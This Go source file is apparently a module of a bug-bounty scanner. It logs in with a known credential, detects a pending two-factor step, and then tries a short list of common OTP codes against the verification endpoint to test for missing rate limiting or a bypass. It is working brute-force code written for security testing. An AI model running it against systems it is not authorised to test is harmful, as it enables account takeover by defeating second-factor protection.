// Package otpbrute tests the second-factor (2FA/OTP/TOTP) verification
// step of a login flow for CWE-307: missing rate-limiting/lockout on
// the code-verification endpoint, and -- where the code is genuinely
// weak/predictable -- an actual bypass.
//
// Real-world shape this is built from (deep research, 2026-10-12): a
// password-step login that requires a second factor almost universally
// does NOT complete the login at that point. Instead it returns a
// distinguishable "partial/pending" response -- commonly a short-lived
// token under a name like tmpToken/mfaToken/challengeId, and/or body
// text naming "two-factor"/"2FA"/"TOTP"/"one-time password" -- and a
// SEPARATE endpoint then takes that token plus a submitted numeric code
// to finish authenticating (OWASP Juice Shop's own real
// routes/2fa.ts verify handler is exactly this shape: body fields
// tmpToken + totpToken, 401 on a wrong code, 200 with a real auth token
// on a right one -- but this package never hardcodes Juice Shop's own
// field names, only the general naming PATTERN, since the same
// password-step-then-separate-code-step shape recurs across unrelated
// real apps and frameworks). Known real-world failure modes this
// package targets: unlimited guesses after the password step succeeds
// (CVE-2026-56450), a guess counter scoped to the wrong object so it
// never actually decrements (CVE-2026-85237), a password-lockout
// control that's never applied to the second-factor step at all
// (CVE-2026-33667), and low-entropy/predictable codes (CVE-2025-42615).
//
// Deliberately generic: every endpoint and field is recognized by SHAPE
// (a regex over the path/field name, or the response's own content),
// never a specific app's route or field name.
package otpbrute

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/cookiejar"
	"regexp"
	"strings"
	"time"

	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/modules/apischema"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityInfo     = "info"
	SeverityMedium   = "medium"
	SeverityHigh     = "high"
	SeverityCritical = "critical"
)

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// passwordFieldNameRe / identityFieldNameRe recognize a login
// endpoint's own two defining fields -- the same "account + secret"
// shape every password login form has, regardless of app.
var passwordFieldNameRe = regexp.MustCompile(`(?i)^pass(word)?$|passwd|pwd`)
var identityFieldNameRe = regexp.MustCompile(`(?i)e[-_]?mail|^login$|^username$|^user$`)

// tempTokenFieldNameRe matches a JSON key that plausibly carries the
// short-lived "login is only partially done" token a password step
// hands back when a second factor is still required.
var tempTokenFieldNameRe = regexp.MustCompile(`(?i)tmp[-_]?token|temp[-_]?token|mfa[-_]?token|2fa[-_]?token|otp[-_]?token|challenge[-_]?(id|token)|pending[-_]?token|partial[-_]?token|pre[-_]?auth[-_]?token`)

// codeFieldNameRe matches a body field that plausibly carries the
// submitted second-factor code itself.
var codeFieldNameRe = regexp.MustCompile(`(?i)^otp$|^totp$|^pin$|^code$|otp[-_]?(code|token)|totp[-_]?(code|token)|verification[-_]?code|two[-_]?factor[-_]?code|2fa[-_]?code|auth[-_]?code|sms[-_]?code|security[-_]?code`)

// twoFARequiredContentRe matches response text naming a second-factor
// step is pending -- a narrow, specific vocabulary (deliberately NOT
// generic failure words like "invalid"/"error") so an unrelated login
// failure is never mistaken for a 2FA-pending state.
var twoFARequiredContentRe = regexp.MustCompile(`(?i)two[-_\s]?factor|\b2fa\b|\btotp\b|one[-_\s]?time[-_\s]?password|verification code|otp required|mfa required|totp_token_required|challenge required`)

// lockoutSignalContentRe matches response text naming an active
// rate-limit/lockout control -- used to tell "the target is actively
// defending this endpoint" apart from "nothing stopped any attempt".
var lockoutSignalContentRe = regexp.MustCompile(`(?i)too many attempts|rate limit|account.*locked|temporarily blocked|try again later|account.*suspended|retry.?after`)

// HasLoginShape reports whether ep looks like a password-login
// endpoint: a POST/PUT/undeclared-method endpoint whose body carries
// both a password-shaped field and an identity-shaped field.
func HasLoginShape(ep apischema.Endpoint) bool {
	if ep.Method != "" && !strings.EqualFold(ep.Method, http.MethodPost) && !strings.EqualFold(ep.Method, http.MethodPut) {
		return false
	}
	var hasPassword, hasIdentity bool
	for _, name := range ep.BodyFields {
		if passwordFieldNameRe.MatchString(name) {
			hasPassword = true
		}
		if identityFieldNameRe.MatchString(name) {
			hasIdentity = true
		}
	}
	return hasPassword && hasIdentity
}

// HasVerifyShape reports whether ep looks like a second-factor
// code-verification endpoint: a POST/PUT endpoint whose body carries a
// code-shaped field.
func HasVerifyShape(ep apischema.Endpoint) bool {
	if !strings.EqualFold(ep.Method, http.MethodPost) && !strings.EqualFold(ep.Method, http.MethodPut) {
		return false
	}
	for _, name := range ep.BodyFields {
		if codeFieldNameRe.MatchString(name) {
			return true
		}
	}
	return false
}

func fetch(ctx context.Context, client *http.Client, method, targetURL string, body io.Reader, contentType string) (status int, respBody string, rawReq string, err error) {
	req, err := http.NewRequestWithContext(ctx, method, targetURL, body)
	if err != nil {
		return 0, "", "", err
	}
	if contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}
	resp, err := client.Do(req)
	if err != nil {
		return 0, "", "", err
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return 0, "", "", err
	}
	return resp.StatusCode, string(raw), rawreq.Capture(req), nil
}

// NewClient builds an http.Client with its own cookie jar -- the login
// step and the verify step MUST share one client/jar, since some real
// apps track "which login is pending a second factor" purely via a
// cookie on the client rather than (or in addition to) a token field in
// the response body. Exported so scan.go can hold the same client
// across its DetectPendingChallenge and BruteForceVerify calls.
func NewClient(ctx context.Context) *http.Client {
	transport := &http.Transport{}
	httpproxy.Apply(ctx, transport)
	jar, _ := cookiejar.New(nil)
	return &http.Client{Timeout: 20 * time.Second, Transport: ratelimit.WrapTransport(ctx, transport), Jar: jar}
}

func bodiesLookSimilar(a, b string) bool {
	if a == b {
		return true
	}
	counts := httpcheck.GroupSimilarCounts([]int{len(a), len(b)}, []string{a, b})
	return counts[0] >= 2
}

// looksLikeBlockOrRedirect reports whether body is a WAF/edge block
// page or a client-redirect interstitial rather than the real
// application's own response -- found in the 2026-10-19 codebase audit
// (same evening a WAF block page false-positived a different oracle
// live, blindsqli/nosqli against raincards.xyz): this package's own
// differential-response brute-force loop (BruteForceVerify, otpCandidates)
// sends many rapid, structurally-identical requests in a tight loop --
// exactly the traffic SHAPE a bot-management/rate-limiting rule is
// built to notice and intervene on asymmetrically (blocking some
// requests but not others for reasons having nothing to do with which
// 2FA code was guessed) -- yet this file had zero blockpage guard
// anywhere despite already importing httpcheck for GroupSimilarCounts.
func looksLikeBlockOrRedirect(body string) bool {
	return httpcheck.LooksLikeBlockPage(body) || httpcheck.LooksLikeClientRedirect(body)
}

func buildJSONBody(ep apischema.Endpoint, overrides map[string]string, extraField, extraValue string) ([]byte, error) {
	fields := map[string]string{}
	for _, name := range ep.BodyFields {
		if v, ok := overrides[name]; ok {
			fields[name] = v
			continue
		}
		if v, ok := ep.ExampleBody[name]; ok && v != "" {
			fields[name] = v
			continue
		}
		fields[name] = "test"
	}
	if extraField != "" {
		if _, already := fields[extraField]; !already {
			fields[extraField] = extraValue
		}
	}
	return json.Marshal(fields)
}

// findTokenField does a recursive, generic walk of a JSON object
// looking for a string value under a key matching tempTokenFieldNameRe
// -- handles both a flat {"tmpToken": "..."} shape and a nested
// {"data": {"tmpToken": "..."}} shape without hardcoding either.
func findTokenField(body string) (field, value string, found bool) {
	var raw map[string]any
	if err := json.Unmarshal([]byte(body), &raw); err != nil {
		return "", "", false
	}
	return scanForTokenField(raw, 0)
}

func scanForTokenField(m map[string]any, depth int) (string, string, bool) {
	if depth > 4 {
		return "", "", false
	}
	for k, v := range m {
		if s, ok := v.(string); ok && tempTokenFieldNameRe.MatchString(k) && s != "" {
			return k, s, true
		}
	}
	for _, v := range m {
		if nested, ok := v.(map[string]any); ok {
			if f, val, ok2 := scanForTokenField(nested, depth+1); ok2 {
				return f, val, true
			}
		}
	}
	return "", "", false
}

// authSuccessFieldNameRe matches a JSON key that plausibly carries a
// real, COMPLETED-authentication artifact -- a full session/auth token
// or JWT handed back ONLY once the second factor has actually passed.
// Deliberately distinct from tempTokenFieldNameRe: a tmpToken/mfaToken/
// challengeId is the still-PENDING token a wrong code also echoes, so it
// must NOT count as proof of a completed auth. This recognizes the
// positive "you are now authenticated" signal (an auth token present in
// the accepted response and absent from the wrong-code baseline).
var authSuccessFieldNameRe = regexp.MustCompile(`(?i)^(authentication|token|jwt|bearer)$|access[-_]?token|auth[-_]?token|id[-_]?token|refresh[-_]?token|session[-_]?(token|id)|bearer[-_]?token`)

// hasAuthSuccessField reports whether body carries a real auth/session
// token field anywhere in its JSON (recursive, generic walk) -- the
// positive auth-outcome marker BruteForceVerify requires before it will
// claim a confirmed bypass. Read-only parsing of an already-fetched
// body; no network traffic.
func hasAuthSuccessField(body string) bool {
	var raw map[string]any
	if err := json.Unmarshal([]byte(body), &raw); err != nil {
		return false
	}
	return scanForAuthSuccessField(raw, 0)
}

func scanForAuthSuccessField(m map[string]any, depth int) bool {
	if depth > 4 {
		return false
	}
	for k, v := range m {
		if s, ok := v.(string); ok && authSuccessFieldNameRe.MatchString(k) && s != "" {
			return true
		}
		if nested, ok := v.(map[string]any); ok {
			if scanForAuthSuccessField(nested, depth+1) {
				return true
			}
		}
	}
	return false
}

// DetectPendingChallenge submits a REAL login (username/password MUST
// be the scan's own already-confirmed-working credential) to loginEp
// and reports whether the response looks like a "password step
// succeeded, a second factor is still required" state rather than
// either a normal immediate success or a normal failure. client should
// come from NewClient and MUST be reused for the following
// BruteForceVerify call, since the pending state can live purely in a
// cookie this call's own response set.
func DetectPendingChallenge(ctx context.Context, client *http.Client, baseURL string, loginEp apischema.Endpoint, username, password string, onAttempt func(string)) (tempTokenField, tempTokenValue string, confirmed bool, rawReq string) {
	if client == nil {
		client = NewClient(ctx)
	}
	fullURL, err := apischema.ResolveURL(baseURL, loginEp)
	if err != nil {
		return "", "", false, ""
	}

	overrides := map[string]string{}
	for _, name := range loginEp.BodyFields {
		if passwordFieldNameRe.MatchString(name) {
			overrides[name] = password
		}
		if identityFieldNameRe.MatchString(name) {
			overrides[name] = username
		}
	}
	reqBody, err := buildJSONBody(loginEp, overrides, "", "")
	if err != nil {
		return "", "", false, ""
	}

	if onAttempt != nil {
		onAttempt("logging in with the scan's own confirmed credential at " + fullURL + " to check for a second-factor step")
	}
	method := strings.ToUpper(loginEp.Method)
	if method == "" {
		method = http.MethodPost
	}
	status, body, raw, err := fetch(ctx, client, method, fullURL, bytes.NewReader(reqBody), "application/json")
	if err != nil {
		return "", "", false, ""
	}

	field, value, haveToken := findTokenField(body)
	contentSaysTwoFA := twoFARequiredContentRe.MatchString(body)
	if !haveToken && !contentSaysTwoFA {
		return "", "", false, "" // a normal success or a normal failure -- no second factor involved here
	}
	_ = status
	return field, value, true, raw
}

// otpCandidates is a short, curated list of weak/predictable
// second-factor codes -- the same "a human attacker's actual first
// move" philosophy this project's secquestion.commonSecurityAnswers
// already applies to security-question answers, grounded here in
// CVE-2025-42615's documented low-entropy/predictable-code pattern and
// well-known weak-PIN research (repeated digits, ascending/descending
// runs, keypad patterns). Deliberately small and bounded -- this
// package proves the ABSENCE of rate-limiting is the real, reportable
// vulnerability (CWE-307), the same way authcrawl's own
// wrongPasswordAttempts tries only 5 wrong passwords rather than
// exhausting the real password space.
var otpCandidates = []string{
	"000000", "111111", "123456", "654321", "121212", "112233",
	"999999", "000001", "102030", "696969", "101010", "010203",
	"0000", "1234", "1111", "4321", "2580", "0852",
}

func randomWrongCode() string {
	return fmt.Sprintf("%06d", (time.Now().UnixNano()/7)%900000+50000)
}

// BruteForceVerify tries otpCandidates against verifyEp (the real
// second-factor code-submission endpoint), using the SAME client
// DetectPendingChallenge used (so any pending-auth cookie carries
// over) and the exact tempTokenField/tempTokenValue DetectPendingChallenge
// discovered, if any. It reports either a confirmed bypass (one of the
// weak candidates worked) or, regardless, whether any rate-limiting/
// lockout was observed across the attempts actually made.
func BruteForceVerify(ctx context.Context, client *http.Client, baseURL string, verifyEp apischema.Endpoint, tempTokenField, tempTokenValue string, onAttempt func(string)) []Finding {
	if client == nil {
		client = NewClient(ctx)
	}
	fullURL, err := apischema.ResolveURL(baseURL, verifyEp)
	if err != nil {
		return nil
	}
	codeField := ""
	for _, name := range verifyEp.BodyFields {
		if codeFieldNameRe.MatchString(name) {
			codeField = name
			break
		}
	}
	if codeField == "" {
		return nil
	}
	method := strings.ToUpper(verifyEp.Method)
	if method == "" {
		method = http.MethodPost
	}

	buildBody := func(code string) ([]byte, error) {
		overrides := map[string]string{codeField: code}
		if tempTokenField != "" {
			overrides[tempTokenField] = tempTokenValue
		}
		return buildJSONBody(verifyEp, overrides, tempTokenField, tempTokenValue)
	}

	if onAttempt != nil {
		onAttempt("establishing the wrong-code baseline for field " + codeField + " at " + fullURL)
	}
	b1, err := buildBody(randomWrongCode())
	if err != nil {
		return nil
	}
	status1, body1, _, err := fetch(ctx, client, method, fullURL, bytes.NewReader(b1), "application/json")
	if err != nil {
		return nil
	}
	b2, err := buildBody(randomWrongCode())
	if err != nil {
		return nil
	}
	status2, body2, _, err := fetch(ctx, client, method, fullURL, bytes.NewReader(b2), "application/json")
	if err != nil {
		return nil
	}
	if looksLikeBlockOrRedirect(body1) || looksLikeBlockOrRedirect(body2) {
		return nil // a WAF/edge interstitial, not the application's own response -- see looksLikeBlockOrRedirect's own doc comment
	}
	if status1 != status2 || !bodiesLookSimilar(body1, body2) {
		return nil // the "wrong code" response isn't even stable against itself -- can't trust a comparison built on it
	}
	wrongStatus, wrongBody := status2, body2
	lockoutObserved := status1 == http.StatusTooManyRequests || status2 == http.StatusTooManyRequests ||
		lockoutSignalContentRe.MatchString(body1) || lockoutSignalContentRe.MatchString(body2)

	var out []Finding
	attempted := 2
	for _, code := range otpCandidates {
		if ctx.Err() != nil || lockoutObserved {
			break
		}
		if onAttempt != nil {
			onAttempt("trying second-factor code " + code + " at " + fullURL)
		}
		reqBody, berr := buildBody(code)
		if berr != nil {
			continue
		}
		status, body, rawReq, err := fetch(ctx, client, method, fullURL, bytes.NewReader(reqBody), "application/json")
		if err != nil {
			continue
		}
		attempted++
		if status == http.StatusTooManyRequests || lockoutSignalContentRe.MatchString(body) {
			lockoutObserved = true
			break
		}
		if looksLikeBlockOrRedirect(body) {
			continue // a WAF/edge interstitial, not a real "this code was accepted" signal -- see looksLikeBlockOrRedirect's own doc comment
		}
		if status == wrongStatus && bodiesLookSimilar(body, wrongBody) {
			continue // same shape as a known-wrong code -- this guess failed too
		}

		// Reproduce once before trusting a one-off difference.
		reqBody2, berr := buildBody(code)
		if berr != nil {
			continue
		}
		status2b, body2b, rawReq2, err := fetch(ctx, client, method, fullURL, bytes.NewReader(reqBody2), "application/json")
		if err != nil || looksLikeBlockOrRedirect(body2b) || status2b != status || !bodiesLookSimilar(body2b, body) {
			continue
		}

		// A real false-positive risk this guards against: a server-side
		// STATE CHANGE unrelated to this specific code being correct --
		// a rate-limit/lockout triggering partway through this loop,
		// worded in a way lockoutSignalContentRe doesn't recognize --
		// would otherwise look identical to a real bypass: it differs
		// from the ORIGINAL wrong-code baseline, and it reproduces (the
		// changed state persists across both fetches above). Submitting
		// one more FRESH, definitely-wrong code right now confirms the
		// baseline itself hasn't shifted -- if a wrong code no longer
		// gets the original "wrong" shape either, something changed
		// server-side that has nothing to do with this candidate being
		// correct.
		freshWrongBody, berr := buildBody(randomWrongCode())
		if berr != nil {
			continue
		}
		freshStatus, freshBody, _, err := fetch(ctx, client, method, fullURL, bytes.NewReader(freshWrongBody), "application/json")
		if err != nil {
			continue
		}
		if freshStatus == http.StatusTooManyRequests || lockoutSignalContentRe.MatchString(freshBody) {
			lockoutObserved = true
			break
		}
		if looksLikeBlockOrRedirect(freshBody) || freshStatus != wrongStatus || !bodiesLookSimilar(freshBody, wrongBody) {
			continue // the baseline itself shifted -- don't trust the earlier difference as a real bypass
		}

		// Upgrade 1: turn the strong differential into a POSITIVE
		// auth-outcome confirmation. Everything above proves the accepted
		// code's response DIFFERS from every wrong code's, reproduces, and
		// survives a fresh-wrong re-baseline (lockout guard) -- but a
		// "different but not actually a bypass" response could still clear
		// all of that. So Exploited:true is kept ONLY when the accepted
		// response ALSO carries a real auth-token/session field (a
		// completed-authentication artifact, NOT the still-pending
		// tmpToken/challenge token) that the wrong-code baseline did NOT. If
		// the differential holds but no such marker is present, the finding
		// is still reported -- downgraded to Exploited:false, a strong
		// differential rather than a proven bypass. Read-only parsing of
		// already-fetched bodies -- no extra requests.
		markerConfirmed := hasAuthSuccessField(body2b) && !hasAuthSuccessField(wrongBody)
		if markerConfirmed {
			out = append(out, Finding{
				Title:    "Second-factor (2FA/OTP) code bypassed with a common/predictable value",
				Severity: SeverityCritical, Exploited: true,
				Description: fmt.Sprintf("Submitting the common/predictable code %q to %s produced a response (status %d, %d bytes) that "+
					"differs from every wrong code's response (status %d, %d bytes), reproduced twice, after only %d attempts with no "+
					"rate-limiting or lockout observed, AND carries a real authentication/session token that every wrong code's response "+
					"lacked -- a positively confirmed completed-auth outcome, not merely a different response shape. This account's "+
					"second-factor protection can be bypassed by anyone who simply tries a short list of common codes -- the entire point "+
					"of requiring a second factor is defeated.",
					code, fullURL, status, len(body), wrongStatus, len(wrongBody), attempted),
				Evidence:   fmt.Sprintf("guessed code: %q | wrong-code baseline: HTTP %d, %d bytes | this guess: HTTP %d, %d bytes | auth-token/session present in accepted response, absent from wrong-code baseline", code, wrongStatus, len(wrongBody), status2b, len(body2b)),
				URL:        fullURL,
				RawRequest: rawReq2,
			})
		} else {
			out = append(out, Finding{
				Title:    "Second-factor (2FA/OTP) code verification: strong accepted-vs-rejected differential (auth success not positively confirmed)",
				Severity: SeverityHigh, Exploited: false,
				Description: fmt.Sprintf("Submitting the common/predictable code %q to %s produced a response (status %d, %d bytes) that "+
					"differs from every wrong code's response (status %d, %d bytes), reproduced twice and surviving a fresh-wrong "+
					"re-baseline, after only %d attempts with no rate-limiting or lockout observed. However, the accepted response did not "+
					"expose a positive auth-success marker (a real authentication/session token present here and absent from every wrong "+
					"code), so a completed authentication could not be positively confirmed from the response alone. Reported as a strong "+
					"differential worth manual verification rather than a proven bypass, to avoid overclaiming.",
					code, fullURL, status, len(body), wrongStatus, len(wrongBody), attempted),
				Evidence:   fmt.Sprintf("guessed code: %q | wrong-code baseline: HTTP %d, %d bytes | this guess: HTTP %d, %d bytes | strong differential, auth-success not positively confirmed", code, wrongStatus, len(wrongBody), status2b, len(body2b)),
				URL:        fullURL,
				RawRequest: rawReq2,
			})
		}
		_ = rawReq
		break // one confirmed bypass is enough
	}

	if len(out) > 0 {
		return out // the bypass finding already says everything that matters
	}

	if lockoutObserved {
		out = append(out, Finding{
			Title:    "Rate limiting/lockout observed on second-factor (2FA/OTP) verification",
			Severity: SeverityInfo,
			Description: fmt.Sprintf("After %d code-verification attempts, a rate-limiting or lockout control activated -- this is the "+
				"correct, defended behavior for a second-factor endpoint.", attempted),
			URL: fullURL,
		})
		return out
	}

	out = append(out, Finding{
		Title:    "No rate limiting/lockout observed on second-factor (2FA/OTP) code verification",
		Severity: SeverityMedium,
		Description: fmt.Sprintf("After %d deliberately wrong second-factor codes, none triggered any rate-limiting, delay, CAPTCHA, or "+
			"lockout (status %d, same response shape every time) -- CWE-307. A second factor is only as strong as the defenses around "+
			"guessing it: without a limit, an attacker who has already obtained or guessed the account's password (or is testing this "+
			"endpoint directly with a stolen/guessed tmpToken-equivalent) can keep submitting codes indefinitely. Even a full 6-digit "+
			"TOTP space (1,000,000 combinations) becomes practically guessable over an extended, unthrottled attack window once no "+
			"control stops repeated attempts, and a shorter or predictable code (see this scan's own bypass findings, if any) can be "+
			"fully exhausted in minutes.", attempted, wrongStatus),
		Evidence: fmt.Sprintf("%d attempts, all status %d, same response shape, no lockout/rate-limit signal", attempted, wrongStatus),
		URL:      fullURL,
	})
	return out
}
